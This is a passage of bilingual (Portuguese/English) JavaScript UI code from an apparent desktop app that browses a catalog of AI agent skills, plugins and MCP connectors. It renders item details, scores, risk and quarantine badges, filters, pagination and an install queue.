                '<span class="tag-neutral mono">' + escHtml((pt() ? "Confiança: " : "Confidence: ") + (it.classification_confidence !== null && it.classification_confidence !== undefined ? Math.round(it.classification_confidence * 100) + "%" : "0%")) + '</span>' +
                (it.classification_source ? '<span class="tag-neutral mono">' + escHtml(it.classification_source) + '</span>' : '') +
              '</div>' +
              (it.subcategories && it.subcategories.length ? '<div class="row-wrap"><span class="muted-note">' + escHtml(pt() ? "Subcategorias:" : "Subcategories:") + '</span>' + it.subcategories.map(function (sb) { return '<span class="tag-neutral mono">' + escHtml(sb) + '</span>'; }).join("") + '</div>' : '') +
              (it.tags && it.tags.length ? '<div class="row-wrap"><span class="muted-note">Tags:</span>' + it.tags.map(function (tg) { return '<span class="tag-neutral mono">#' + escHtml(tg) + '</span>'; }).join("") + '</div>' : '') +
              (it.classification_evidence && it.classification_evidence.length ? '<div class="evidence-list">' + it.classification_evidence.map(function (ev) { return '<span class="tag-neutral mono">' + escHtml(ev) + '</span>'; }).join("") + '</div>' : '') +
            '</div>' +
            '<div class="detail-box">' +
              '<div class="row-wrap">' +
                '<span class="meta-inline">' + uiIcon("origin", 15) + ' <strong class="mono">' + escHtml(it.repo || it.creator) + '</strong></span>' +
                (it.source_registry ? '<span class="tag-neutral mono">' + escHtml(it.source_registry) + '</span>' : '') +
                (it.license ? '<span class="tag-neutral mono">' + escHtml(it.license) + '</span>' : '') +
                (it.description_from_metadata ? '<span class="tag-wait">' + escHtml(pt() ? "Resumo gerado por metadados" : "Summary from metadata") + '</span>' : '') +
                '<a class="origin-link js-tip-target" href="' + escHtml(it.repo_url) + '" target="_blank" rel="noopener noreferrer" aria-label="' + escHtml((pt() ? "Abrir origem externa: " : "Open external source: ") + it.repo_url) + '" data-tip="' + escHtml(pt() ? "Abrir no navegador padrão" : "Open in default browser") + '" style="display:inline-flex;align-items:center;gap:5px;">' + actIco("act-external-link", 15) + '<span>' + escHtml(it.repo_url) + '</span></a>' +
              '</div>' +
              '<div class="badge-row">' +
                normalizedCompatBadges(itemCompatBadges(it)).map(function (b) { return compatBadgeHtml(b, true); }).join("") +
                (it.compat_confidence !== null && it.compat_confidence !== undefined ? '<span class="tag-neutral mono">' + escHtml("Compat.: " + Math.round(it.compat_confidence * 100) + "%") + '</span>' : '') +
              '</div>' +
              (it.compat_evidence && it.compat_evidence.length ? '<div class="evidence-list">' + it.compat_evidence.map(function (ev) { return '<span class="tag-neutral mono">' + escHtml(ev) + '</span>'; }).join("") + '</div>' : '') +
            '</div>' +
            (it.prerequisites && it.prerequisites.length ? '<div class="detail-box"><strong>' + escHtml(pt() ? "Pré-requisitos" : "Prerequisites") + '</strong>' + it.prerequisites.map(function (pr) { return '<span>• ' + escHtml(pr) + '</span>'; }).join("") + '</div>' : '') +
            (it.risk_flags && it.risk_flags.length ? '<div class="detail-box"><div class="row-wrap"><img src="assets/branding/skillupe-penguin-04.png" alt="" aria-hidden="true" width="32" height="32" class="mascot-inline" /><strong style="display:inline-flex;align-items:center;gap:6px;">' + uiIcon("quarantine", 16) + ' ' + escHtml(pt() ? "Alertas de risco" : "Risk alerts") + '</strong></div>' + it.risk_flags.map(function (r) { return '<span>• ' + escHtml(r) + '</span>'; }).join("") + '</div>' : '') +
            (it.safe_guide_pt ? '<div class="detail-box"><strong style="display:inline-flex;align-items:center;gap:6px;">' + uiIcon("mod", 16) + ' ' + escHtml(pt() ? "Guia seguro (sem patch automático)" : "Safe guide (no auto-patching)") + '</strong><span>' + escHtml(pt() ? it.safe_guide_pt : it.safe_guide_en) + '</span></div>' : '') +
            '<div class="score-hero">' +
              scoreRingSvg(sc.composite) +
              '<div style="flex:1;min-width:200px;display:flex;flex-direction:column;gap:4px;">' +
                '<strong style="display:inline-flex;align-items:center;gap:6px;">' + uiIcon("score", 16) + ' ' + escHtml(pt() ? "Score composto auditável" : "Auditable composite score") + '</strong>' +
                '<span class="muted-note">' + escHtml(sc.composite !== null ? (fmtNum(sc.composite) + "/100 · " + (pt() ? "dado ausente nunca conta como zero" : "missing data is never zero")) : (pt() ? "Sem score (dados ausentes)" : "No score (missing data)")) + '</span>' +
                '<span class="muted-note" style="font-size:12px;">' + escHtml((pt() ? it.relation_reason_pt : it.relation_reason_en) || (pt() ? "Soma nova capacidade verificada do catálogo." : "Adds verified capability from the catalog.")) + '</span>' +
              '</div>' +
            '</div>' +
            '<div class="metric-grid">' + metricCards.map(function (mc) {
              return '<div class="metric-card">' +
                '<div class="metric-card-top"><span class="meta-inline">' + uiIcon(mc.icon, 15) + ' ' + escHtml(mc.lbl) + '</span><span class="tag-neutral mono">' + mc.weight + '</span></div>' +
                '<div class="metric-big' + (mc.val === null ? ' is-missing' : '') + '">' + escHtml(mc.val === null ? (pt() ? "Ausente" : "Missing") : mc.val) + '</div>' +
                '<span class="muted-note" style="font-size:11.5px;">' + escHtml(mc.grp + " · " + it.collected_at) + '</span>' +
              '</div>';
            }).join("") + '</div>' +
            (sc.components && sc.components.length ? '<details class="roots-details"><summary>' + escHtml(pt() ? "Auditoria técnica completa do cálculo" : "Full technical score breakdown") + '</summary><table class="score-table"><thead><tr><th>' + (pt() ? 'Métrica' : 'Metric') + '</th><th>' + (pt() ? 'Grupo' : 'Group') + '</th><th>' + (pt() ? 'Peso' : 'Weight') + '</th><th>' + (pt() ? 'Valor' : 'Value') + '</th><th>' + (pt() ? 'Coleta' : 'Collected') + '</th></tr></thead><tbody>' +
              sc.components.map(function (c) {
                return '<tr><td>' + escHtml(c.metric) + '</td><td>' + escHtml(c.source_group) + '</td><td class="mono">' + Math.round(c.weight * 100) + '%</td><td class="mono">' + escHtml(c.value_present && !isNaN(Number(c.raw_display)) ? fmtNum(Number(c.raw_display)) : c.raw_display) + '</td><td class="mono">' + escHtml(c.collected_at) + '</td></tr>';
              }).join("") + '</tbody></table></details>' : '') +
            (it.forks_grouped && it.forks_grouped.length ? '<details class="roots-details"><summary><span class="meta-inline">' + uiIcon("fork", 15) + ' ' + escHtml(t.forksTitle.replace("{n}", String(it.forks_grouped.length))) + '</span></summary>' + it.forks_grouped.map(function (f) { return '<p style="margin:4px 0;"><strong class="mono">' + escHtml(f.repo) + '</strong>' + (f.is_canonical ? ' [Canônica provável]' : '') + ': ' + escHtml(f.basis) + '</p>'; }).join("") + '</details>' : '') +
            '<div class="row-wrap">' +
              '<button type="button" class="btn-primary" id="btnCatAddQueue"' + (inQ ? ' disabled' : '') + '>' + actIco(inQ ? "act-queue-ok" : "act-queue-add", 16) + '<span>' + escHtml(inQ ? t.btnInQueue : t.btnAddQueue) + '</span></button>' +
              (it.tab === "skills" ? '<button type="button" class="btn" id="btnCatSendBuilder">' + actIco("act-send-builder", 16) + '<span>' + escHtml(t.btnSendBuilder) + '</span></button>' : '') +
            '</div>' +
          '</div>';
          document.getElementById("btnCatBack").onclick = function () {
            const prevId = state.catLastTriggerId;
            state.catalogDetailId = null;
            state.fullCatalogDetailItem = null;
            renderAll();
            const cardBtn = prevId ? findCardByDataId(".js-open-cat", prevId) : null;
            focusFirstAvailable([cardBtn, "#btnToggleFilters", "#globalSearch"]);
          };
          document.getElementById("btnCatAddQueue").onclick = async function () {
            if (hasTauri()) state.queue = await window.__TAURI__.core.invoke("queue_add_item", { item: it });
            else if (!state.queue.items.some(function (x) { return x.id === it.id; })) state.queue.items.push(Object.assign({ installed_in_sandbox: false, archived_previous_path: null }, it));
            renderAll();
            focusFirstAvailable(["#btnCatSendBuilder", "#btnCatBack"]);
          };
          const sbBtn = document.getElementById("btnCatSendBuilder");
          if (sbBtn) sbBtn.onclick = function () {
            if (!state.builderSkills.some(function (s) { return s.name === it.name; })) {
              state.builderSkills.push({ id: it.id, cat: it.category || "be3", domain_category: it.domain_category || "uncategorized", compat_badges: itemCompatBadges(it), icon: iconForCategory(it.category || "be3"), name: it.name, creator: it.creator, isLocal: false, desc: pt() ? it.short_desc_pt : it.short_desc_en, requiredMcp: null, selected: true, pinned: false, excluded: false });
            } else {
              state.builderSkills.forEach(function (s) { if (s.name === it.name) s.selected = true; });
            }
            navigateToView("builder", { focusSelector: "#btnToggleManifest" });
          };
          if (state.focusDetailBackOnce) {
            state.focusDetailBackOnce = false;
            document.getElementById("btnCatBack").focus();
          }
          return;
        }
      }

      const PAGE_SIZE = 48;
      let filtered = [];
      let totalMatchedCount = 0;
      let totalPages = 1;
      let startIdx = 0;
      let pageItems = [];
      let subList = [];

      if (usingRustPaged) {
        const modeTag = usingFull ? "full" : "bundled";
        const qKey = JSON.stringify([modeTag, state.view, q, state.fCategory, state.fSubcategory, state.fTag, state.cli, state.fRisk, state.fConfidence, state.catalogSort, state.catalogPage]);
        if (state.fullCatalogQueryKey !== qKey) {
          state.fullCatalogQueryKey = qKey;
          queryRustCatalogPage();
        }
        const pd = state.fullCatalogPageData;
        if (pd && pd.ok) {
          totalMatchedCount = pd.total_matched;
          totalPages = pd.total_pages || 1;
          if (state.catalogPage > totalPages) state.catalogPage = totalPages;
          startIdx = (pd.page - 1) * PAGE_SIZE;
          pageItems = pd.items || [];
          subList = pd.subcategories || [];
        }
      } else {
        filtered = filterCatalogItems(catList, q);
        if (state.catalogSort === "stars") filtered.sort(function (a, b) { return (b.github_stars || -1) - (a.github_stars || -1); });
        else if (state.catalogSort === "recent") filtered.sort(function (a, b) { return (a.recent_activity_days !== null && a.recent_activity_days !== undefined ? a.recent_activity_days : 999999) - (b.recent_activity_days !== null && b.recent_activity_days !== undefined ? b.recent_activity_days : 999999); });
        else if (state.catalogSort === "name") filtered.sort(function (a, b) { return a.name.localeCompare(b.name); });
        else filtered.sort(function (a, b) {
          const ar = Boolean(a.quarantine_required || (a.risk_flags && a.risk_flags.length));
          const br = Boolean(b.quarantine_required || (b.risk_flags && b.risk_flags.length));
          if (ar !== br) return ar ? 1 : -1;
          return ((b.score && b.score.composite) || -1) - ((a.score && a.score.composite) || -1);
        });
        totalMatchedCount = filtered.length;
        totalPages = Math.max(1, Math.ceil(totalMatchedCount / PAGE_SIZE));
        if (state.catalogPage > totalPages) state.catalogPage = totalPages;
        if (state.catalogPage < 1) state.catalogPage = 1;
        startIdx = (state.catalogPage - 1) * PAGE_SIZE;
        pageItems = filtered.slice(startIdx, startIdx + PAGE_SIZE);
        const subSet = new Set();
        catList.forEach(function (it) {
          if (state.view !== "home" && it.tab !== state.view) return;
          if (state.fCategory === "all" || (it.domain_category || "uncategorized") === state.fCategory) {
            (it.subcategories || []).forEach(function (s) { subSet.add(s); });
          }
        });
        subList = Array.from(subSet).sort();
        if (state.fSubcategory !== "all" && !subSet.has(state.fSubcategory)) {
          state.fSubcategory = "all";
        }
      }

      const tabTitle = state.view === "home" ? t.expLeadTitle : ({ skills: t.navSkills, plugins: t.navPlugins, mods: t.navMods, connectors: t.navConnectors }[state.view] || state.view);
      const snap = state.snapshotMeta;
      const fcSt = state.fullCatalogStatus;
      const totTotal = usingFull && fcSt ? fcSt.total_items : (snap && snap.total_items ? snap.total_items : catList.length);
      const totSkills = usingFull && fcSt ? fcSt.skills_count : (snap && snap.skills_count !== undefined ? snap.skills_count : catList.filter(function (x) { return x.tab === "skills"; }).length);
      const totPlugins = usingFull && fcSt ? fcSt.plugins_count : (snap && snap.plugins_count !== undefined ? snap.plugins_count : catList.filter(function (x) { return x.tab === "plugins"; }).length);
      const totMods = usingFull && fcSt ? fcSt.mods_count : (snap && snap.mods_count !== undefined ? snap.mods_count : catList.filter(function (x) { return x.tab === "mods"; }).length);
      const totConn = usingFull && fcSt ? fcSt.connectors_count : (snap && snap.connectors_count !== undefined ? snap.connectors_count : catList.filter(function (x) { return x.tab === "connectors"; }).length);
      const netLbl = (state.updater && state.updater.network_mode === "offline")
        ? "Offline"
        : ((state.updater && state.updater.network_mode === "rate_limit") ? "Rate limit" : (pt() ? "Pronto offline" : "Offline-ready"));
      const srcLbl = usingFull
        ? (pt() ? "Catálogo completo (paginado Rust)" : "Full catalog (Rust paginated)")
        : (snap && snap.delivery_source === "cache_local"
          ? (snap.manifest && snap.manifest.mode === "supabase-incremental-cache"
            ? (pt() ? "Supabase (sincronizado · Rust)" : "Supabase (synced · Rust)")
            : (pt() ? "Cache local (Rust)" : "Local cache (Rust)"))
          : (pt() ? "Catálogo embutido v" + (snap ? snap.manifest.schema_version : "2.3") + " (Rust)" : "Bundled catalog v" + (snap ? snap.manifest.schema_version : "2.3") + " (Rust)"));
      const fullToggleBtn = (fcSt && fcSt.installed)
        ? '<button type="button" class="btn" id="btnQuickToggleFull">' + actIco("act-install", 14) + '<span>' + escHtml(usingFull ? (pt() ? "Voltar ao embutido (12k)" : "Switch to bundled (12k)") : (pt() ? "Usar completo (" + fmtNum(fcSt.total_items) + ")" : "Use full (" + fmtNum(fcSt.total_items) + ")")) + '</span></button>'
        : '<button type="button" class="btn" id="btnQuickOpenFullSettings">' + actIco("act-install", 14) + '<span>' + escHtml(pt() ? "Baixar completo (155k)" : "Download full (155k)") + '</span></button>';
      const snapBar = snap
        ? '<div class="snap-strip" id="catalogSummaryStrip">' +
            (usingFull && fcSt ? '<span class="tag-ok">' + uiIcon("verified", 14) + ' Full SHA-256 OK</span>' : '<span class="tag-ok">' + uiIcon("verified", 14) + ' Snapshot SHA-256 OK</span>') +
            '<span class="tag-pack">' + escHtml(fmtNum(totTotal) + (pt() ? ' total' : ' total')) + '</span>' +
            '<span class="tag-neutral">' + escHtml(fmtNum(totSkills) + ' Skills · ' + fmtNum(totPlugins) + ' Plugins · ' + fmtNum(totMods) + ' Mods · ' + fmtNum(totConn) + (pt() ? ' Conectores/MCP' : ' Connectors/MCP')) + '</span>' +
            '<span class="tag-neutral">' + escHtml(srcLbl + ' · ' + netLbl) + '</span>' +
            '<span class="mono muted-note">' + escHtml(usingFull && fcSt && fcSt.generated_at_utc ? fcSt.generated_at_utc : snap.manifest.generated_at_utc) + '</span>' +
            fullToggleBtn +
            (state.fullCatalogLoading ? '<span class="tag-wait">' + escHtml(pt() ? 'Consultando índice Rust...' : 'Querying Rust index...') + '</span>' : '') +
            (!state.fullCatalogOk && state.fullCatalogMsg ? '<span class="tag-quar">' + escHtml(state.fullCatalogMsg) + '</span>' : '') +
            (snap.fallback_reason ? '<span class="tag-wait">' + escHtml(snap.fallback_reason) + '</span>' : '') +
            '<details class="roots-details" style="margin:0;"><summary style="min-height:28px;">' + escHtml(pt() ? 'Cobertura, exclusões e lacunas' : 'Coverage, exclusions & gaps') + '</summary>' +
              '<p style="margin:4px 0;"><strong>Method:</strong> <span class="mono">' + escHtml(usingFull ? 'release-full-catalog (rust-paginated)' : (snap.manifest.method_version + ' (' + snap.manifest.mode + ')')) + '</span> · <strong>SHA-256:</strong> <span class="mono">' + escHtml((usingFull && fcSt && fcSt.sha256_gz ? fcSt.sha256_gz : snap.manifest.sha256).slice(0, 16)) + '...</span></p>' +
              '<p style="margin:4px 0;"><strong>' + (pt() ? 'Lacunas conhecidas:' : 'Known gaps:') + '</strong> ' + escHtml(snap.manifest.known_gaps.join(" | ")) + '</p>' +
            '</details>' +
          '</div>'
        : '<div class="snap-strip"><span class="tag-neutral">' + escHtml(t.expNotice) + '</span></div>';

      const selCatTag = state.fCategory === "all"
        ? '<span class="cat-dd-tag-sq"><img src="assets/badges/nav-home.png" alt="" aria-hidden="true" /></span><span>' + escHtml(pt() ? "Todas" : "All") + '</span>'
        : '<span class="cat-dd-tag-sq b-cat-' + escHtml(state.fCategory) + '"><img src="assets/badges/' + escHtml(catIconFile(state.fCategory)) + '" alt="" aria-hidden="true" /></span><span>' + escHtml(domainLabel(state.fCategory)) + '</span>';
      const catMenuOpts = '<button type="button" role="option" class="cat-dd-opt" data-val="all" aria-selected="' + (state.fCategory === "all" ? "true" : "false") + '"><span class="cat-dd-tag-sq"><img src="assets/badges/nav-home.png" alt="" aria-hidden="true" /></span><span>' + escHtml(pt() ? "Todas" : "All") + '</span></button>' +
        Object.keys(DOMAIN_LABELS).map(function (k) {
          return '<button type="button" role="option" class="cat-dd-opt" data-val="' + k + '" aria-selected="' + (state.fCategory === k ? "true" : "false") + '"><span class="cat-dd-tag-sq b-cat-' + k + '"><img src="assets/badges/' + k + '.png" alt="" aria-hidden="true" /></span><span>' + escHtml(domainLabel(k)) + '</span></button>';
        }).join("");
      const filterPanelHtml = state.filtersOpen
        ? '<div class="filter-panel" id="catalogFilterPanel">' +
            '<div class="filter-field"><span id="lblFltCat" style="font-size:11.5px;font-weight:600;color:var(--text-secondary);">' + escHtml(pt() ? "Categoria" : "Category") + '</span>' +
              '<div class="cat-dd" id="catFilterDropdown">' +
                '<button type="button" id="fltCatBtn" class="cat-dd-trigger" aria-haspopup="listbox" aria-expanded="false" aria-labelledby="lblFltCat fltCatBtn"><span class="cat-dd-val">' + selCatTag + '</span><span class="cat-dd-caret" aria-hidden="true"></span></button>' +
                '<div id="fltCatList" class="cat-dd-menu" role="listbox" aria-labelledby="lblFltCat" hidden>' + catMenuOpts + '</div>' +
              '</div>' +
            '</div>' +
            '<div class="filter-field"><label for="fltSub">' + escHtml(pt() ? "Subcategoria" : "Subcategory") + '</label><select id="fltSub" class="cli-select"><option value="all">' + (pt() ? "Todas" : "All") + '</option>' + subList.map(function (s) { return '<option value="' + escHtml(s) + '">' + escHtml(s) + '</option>'; }).join("") + '</select></div>' +
            '<div class="filter-field"><label for="fltTag">Tag</label><input id="fltTag" class="text-field mono" type="search" placeholder="ex: react, owasp..." value="' + escHtml(state.fTag) + '" /></div>' +
            '<div class="filter-field"><label for="fltRisk">' + escHtml(pt() ? "Risco" : "Risk") + '</label><select id="fltRisk" class="cli-select"><option value="all">' + (pt() ? "Todos" : "All") + '</option><option value="clean">' + (pt() ? "Somente limpos" : "Clean only") + '</option><option value="quarantine">' + (pt() ? "Somente quarentena" : "Quarantine only") + '</option></select></div>' +
            '<div class="filter-field"><label for="fltConf">' + escHtml(pt() ? "Confiança" : "Confidence") + '</label><select id="fltConf" class="cli-select"><option value="all">' + (pt() ? "Todas" : "All") + '</option><option value="high">' + (pt() ? "Alta (>=80%)" : "High (>=80%)") + '</option><option value="medium">' + (pt() ? "Média (60-79%)" : "Medium (60-79%)") + '</option><option value="low">' + (pt() ? "Baixa (<60%)" : "Low (<60%)") + '</option><option value="uncat">' + escHtml(domainLabel("uncategorized")) + '</option></select></div>' +
          '</div>'
        : '';

      const pageBarHtml = totalMatchedCount > PAGE_SIZE
        ? '<div class="pagination-bar">' +
            '<span class="muted-note">' + escHtml((pt() ? "Mostrando " : "Showing ") + fmtNum(startIdx + 1) + (pt() ? " a " : " to ") + fmtNum(Math.min(startIdx + PAGE_SIZE, totalMatchedCount)) + (pt() ? " de " : " of ") + fmtNum(totalMatchedCount)) + '</span>' +
            '<div class="row-wrap">' +
              '<button type="button" class="btn" id="btnCatPrev"' + (state.catalogPage <= 1 ? ' disabled' : '') + '>' + escHtml(pt() ? "← Anterior" : "← Previous") + '</button>' +
              '<span class="tag-neutral mono">' + state.catalogPage + ' / ' + totalPages + '</span>' +
              '<button type="button" class="btn" id="btnCatNext"' + (state.catalogPage >= totalPages ? ' disabled' : '') + '>' + escHtml(pt() ? "Próxima →" : "Next →") + '</button>' +
            '</div>' +
          '</div>'
        : '';

      root.innerHTML = '<div class="space-between">' +
          '<div class="row-wrap"><img src="assets/branding/skillupe-penguin-05.png" alt="" aria-hidden="true" width="32" height="32" class="mascot-inline" /><h1 class="page-h1">' + escHtml(tabTitle) + ' (' + fmtNum(totalMatchedCount) + ')</h1></div>' +
          '<div class="row-wrap">' +
            '<button type="button" class="btn" id="btnToggleFilters" aria-expanded="' + (state.filtersOpen ? 'true' : 'false') + '">' + escHtml((pt() ? "Filtros" : "Filters") + (hasActiveFilters() ? " ●" : "")) + '</button>' +
            (hasActiveFilters() ? '<button type="button" class="btn" id="btnClearFilters">' + escHtml(pt() ? "Limpar filtros" : "Clear filters") + '</button>' : '') +
            '<label for="catSortSelect" class="sr-only">' + escHtml(t.expSortLbl) + '</label>' +
            '<select id="catSortSelect" class="cli-select"><option value="score">' + escHtml(t.expSortScore) + '</option><option value="stars">' + escHtml(t.expSortStars) + '</option><option value="recent">' + escHtml(pt() ? "Atividade recente" : "Recent activity") + '</option><option value="name">' + escHtml(t.expSortName) + '</option></select>' +
          '</div>' +
        '</div>' +
        snapBar +
        filterPanelHtml +
        (pageItems.length === 0
          ? '<div class="detail-panel empty-state-box"><img src="assets/branding/skillupe-penguin-09.png" alt="" aria-hidden="true" width="64" height="64" class="mascot-inline" /><p class="muted-note" style="margin:0;">' + escHtml(state.fullCatalogLoading ? (pt() ? "Carregando página do catálogo completo no motor Rust..." : "Loading full catalog page in Rust engine...") : (pt() ? "Nenhum item corresponde à busca e aos filtros atuais." : "No items match the current search and filters.")) + '</p></div>'
          : '<div class="card-grid">' + pageItems.map(function (it) {
              const rawDesc = (pt() ? it.short_desc_pt : it.short_desc_en) || it.short_desc_en || it.short_desc_pt || "";
              const shortDesc = rawDesc.length > 96 ? rawDesc.slice(0, 93).trim() + "..." : rawDesc;
              const dom = it.domain_category || "uncategorized";
              const isRisk = Boolean(it.quarantine_required || (it.risk_flags && it.risk_flags.length));
              const isVer = it.data_origin === "real_github_verified" || it.data_origin === "mcp_registry_verified";
              return '<article class="catalog-card' + (isRisk ? ' is-risk' : '') + '">' +
                '<button type="button" class="card-main-btn js-open-cat" data-id="' + escHtml(it.id) + '">' +
                  '<div class="node-head" style="width:100%;align-items:center;">' +
                    '<span class="card-icon-lg" aria-hidden="true"><img src="' + escHtml(itemPrimaryIconSrc(it)) + '" alt="" aria-hidden="true" width="28" height="28" class="card-badge-ico" /></span>' +
                    '<strong class="mono" style="flex:1;min-width:0;overflow-wrap:anywhere;">' + escHtml(it.name) + '</strong>' +
                  '</div>' +
                  '<span style="font-size:12.5px;color:var(--text-primary);">' + escHtml(shortDesc) + '</span>' +
                  '<div class="row-wrap">' +
                    '<span class="meta-inline">' + (isVer ? uiIcon("verified", 14) : uiIcon("origin", 14)) + ' ' + escHtml(originTagLabel(it.data_origin)) + '</span>' +
                    (it.github_stars ? '<span class="meta-inline mono">' + uiIcon("star", 14) + ' ' + fmtNum(it.github_stars) + '</span>' : '') +
                  '</div>' +
                '</button>' +
                '<div class="card-badge-footer">' +
                  compatBadgesSquareHtml(itemCompatBadges(it)) +
                  typeBadgeSquareHtml(it) +
                  catBadgeSquareHtml(dom) +
                  (isRisk ? quarantineBadgeSquareHtml() : '') +
                '</div>' +
              '</article>';
            }).join("") + '</div>') +
        pageBarHtml;

      document.getElementById("catSortSelect").value = state.catalogSort;
      document.getElementById("catSortSelect").onchange = function () { state.catalogSort = this.value; state.catalogPage = 1; renderOtherView(); };
      document.getElementById("btnToggleFilters").onclick = function () { state.filtersOpen = !state.filtersOpen; renderOtherView(); };
      const clrBtn = document.getElementById("btnClearFilters");
      if (clrBtn) clrBtn.onclick = function () {
        state.fCategory = "all"; state.fSubcategory = "all"; state.fTag = ""; state.fRisk = "all"; state.fConfidence = "all"; state.catalogPage = 1;
        renderOtherView();
      };
      if (state.filtersOpen) {
        const ddBtn = document.getElementById("fltCatBtn");
        const ddList = document.getElementById("fltCatList");
        if (ddBtn && ddList) {
          const closeDd = function (returnFocus) {
            ddList.hidden = true;
            ddBtn.setAttribute("aria-expanded", "false");
            ddBtn.removeAttribute("aria-controls");
            if (returnFocus) ddBtn.focus();
          };
          const openDd = function () {
            ddList.hidden = false;
            ddBtn.setAttribute("aria-expanded", "true");
            ddBtn.setAttribute("aria-controls", "fltCatList");
            const cur = ddList.querySelector('[aria-selected="true"]') || ddList.querySelector(".cat-dd-opt");
            if (cur) cur.focus();
          };
          ddBtn.onclick = function (e) {
            e.stopPropagation();
            if (ddList.hidden) openDd();
            else closeDd(false);
          };
          ddBtn.onkeydown = function (e) {
            if (e.key === "ArrowDown" || e.key === "Enter" || e.key === " ") {
              e.preventDefault();
              openDd();
            }
          };
          const opts = Array.from(ddList.querySelectorAll(".cat-dd-opt"));
          opts.forEach(function (opt, idx) {
            opt.onclick = function (e) {
              e.stopPropagation();
              state.fCategory = opt.getAttribute("data-val") || "all";
              state.fSubcategory = "all";
              state.catalogPage = 1;
              closeDd(false);
              renderOtherView();
              const nb = document.getElementById("fltCatBtn");
              if (nb) nb.focus();
            };
            opt.onkeydown = function (e) {
              if (e.key === "Escape") { e.preventDefault(); closeDd(true); }
              else if (e.key === "ArrowDown") { e.preventDefault(); opts[(idx + 1) % opts.length].focus(); }
              else if (e.key === "ArrowUp") { e.preventDefault(); opts[(idx - 1 + opts.length) % opts.length].focus(); }
              else if (e.key === "Home") { e.preventDefault(); opts[0].focus(); }
              else if (e.key === "End") { e.preventDefault(); opts[opts.length - 1].focus(); }
            };
          });
        }
        const bindSel = function (id, key, resetSub) {
          const el = document.getElementById(id);
          if (!el) return;
          el.value = state[key];
          el.onchange = function () { state[key] = this.value; if (resetSub) state.fSubcategory = "all"; state.catalogPage = 1; renderOtherView(); };
        };
        bindSel("fltSub", "fSubcategory", false);
        bindSel("fltRisk", "fRisk", false);
        bindSel("fltConf", "fConfidence", false);
        const tagEl = document.getElementById("fltTag");
        if (tagEl) tagEl.oninput = function () { state.fTag = this.value; state.catalogPage = 1; renderOtherView(); };
      }
      const prevBtn = document.getElementById("btnCatPrev");
      if (prevBtn) prevBtn.onclick = function () { state.catalogPage = Math.max(1, state.catalogPage - 1); renderOtherView(); window.scrollTo(0, 0); };
      const nextBtn = document.getElementById("btnCatNext");
      if (nextBtn) nextBtn.onclick = function () { state.catalogPage = Math.min(totalPages, state.catalogPage + 1); renderOtherView(); window.scrollTo(0, 0); };
      const bQFull = document.getElementById("btnQuickToggleFull");
      if (bQFull) bQFull.onclick = function () { state.useFullCatalog = !state.useFullCatalog; state.catalogPage = 1; state.fullCatalogQueryKey = ""; renderOtherView(); };
      const bQSet = document.getElementById("btnQuickOpenFullSettings");
      if (bQSet) bQSet.onclick = function () { navigateToView("settings", { focusSelector: "#btnDownloadFullCatalog" }); };
      document.querySelectorAll(".js-open-cat").forEach(function (b) {
        b.onclick = async function () {
          const cid = b.getAttribute("data-id");
          state.catLastTriggerId = cid;
          state.catalogDetailId = cid;
          state.focusDetailBackOnce = true;
          if (usingRustPaged) {
            try {
              const cmd = usingFull ? "get_full_catalog_item_detail" : "get_bundled_catalog_item_detail";
              state.fullCatalogDetailItem = await window.__TAURI__.core.invoke(cmd, { itemId: cid });
            } catch (_) {
              state.fullCatalogDetailItem = pageItems.find(function (x) { return x.id === cid; }) || null;
            }
          } else {
            state.fullCatalogDetailItem = null;
          }
          renderOtherView();
        };
      });
      return;
    }

    // FILA DE ESPERA PERSISTENTE (Alt+3)
    if (state.view === "queue") {
      const qItems = state.queue.items || [];
      if (state.queueDetailId) {
        const it = qItems.find(function (x) { return x.id === state.queueDetailId; });
        if (it) {
          const rel = relationBadge(it);
          const currentLocal = state.inventory.entries.find(function (e) { return e.name.toLowerCase() === (it.relation_target || it.name).toLowerCase(); });
          root.innerHTML = '<div class="detail-panel">' +
            '<div><button type="button" class="btn" id="btnQBack">← ' + escHtml(pt() ? "Voltar à Fila" : "Back to Queue") + '</button></div>' +
            '<div class="row-wrap"><img src="' + escHtml(itemPrimaryIconSrc(it)) + '" alt="" aria-hidden="true" width="32" height="32" class="detail-badge-ico" /><h1 class="page-h1">' + escHtml(it.name) + '</h1>' + typeBadgeHtml(it, true) + catBadgeHtml(it.domain_category || "uncategorized", true) + '<span class="' + rel.cls + '">' + escHtml(rel.lbl) + '</span>' + (it.installed_in_sandbox ? '<span class="tag-ok">Sandbox OK</span>' : '') + '</div>' +
            '<div class="badge-row">' + normalizedCompatBadges(itemCompatBadges(it)).map(function (b) { return compatBadgeHtml(b, true); }).join("") + '</div>' +
            '<div class="detail-box"><span class="meta-inline">' + uiIcon("origin", 14) + ' <strong class="mono">' + escHtml(it.repo || it.creator || "") + '</strong></span>' + (it.risk_flags && it.risk_flags.length ? it.risk_flags.map(function (rf) { return '<span class="tag-quar">• ' + escHtml(rf) + '</span>'; }).join("") : '') + '</div>' +
            '<div class="detail-box"><strong>' + escHtml(t.qCompareTitle) + '</strong><div class="compare-grid">' +
              '<div class="detail-box"><strong>' + escHtml(pt() ? "Instalado atual" : "Currently installed") + '</strong><span>' + escHtml(currentLocal ? currentLocal.name + " (" + currentLocal.source + ")" : (pt() ? "Não instalado" : "Not installed")) + '</span></div>' +
              '<div class="detail-box"><strong>' + escHtml(pt() ? "Na Fila (proposto)" : "Queued (proposed)") + '</strong><span>' + escHtml(it.name + " (" + it.creator + ")") + '</span><span class="muted-note">' + escHtml(pt() ? it.relation_reason_pt : it.relation_reason_en) + '</span></div>' +
            '</div></div>' +
            (it.safe_guide_pt ? '<div class="detail-box"><strong style="color:var(--brand-red-vivid);">' + escHtml(pt() ? "Guia seguro (sem patch automático)" : "Safe guide (no auto-patching)") + '</strong><span>' + escHtml(pt() ? it.safe_guide_pt : it.safe_guide_en) + '</span></div>' : '') +
            (state.queueMsg ? '<div class="detail-box"><span class="tag-ok">' + escHtml(state.queueMsg) + '</span></div>' : '') +
            '<div class="row-wrap">' +
              '<button type="button" class="btn-primary" id="btnQInstOne">' + actIco("act-install", 16) + '<span>' + escHtml(t.qConfirmBtn) + '</span></button>' +
              (it.archived_previous_path ? '<button type="button" class="btn" id="btnQRollback">' + actIco("act-rollback", 16) + '<span>' + escHtml(t.qRollbackRep) + '</span></button>' : '') +
              (it.tab === "skills" ? '<button type="button" class="btn" id="btnQSendBuilder">' + actIco("act-send-builder", 16) + '<span>' + escHtml(t.btnSendBuilder) + '</span></button>' : '') +
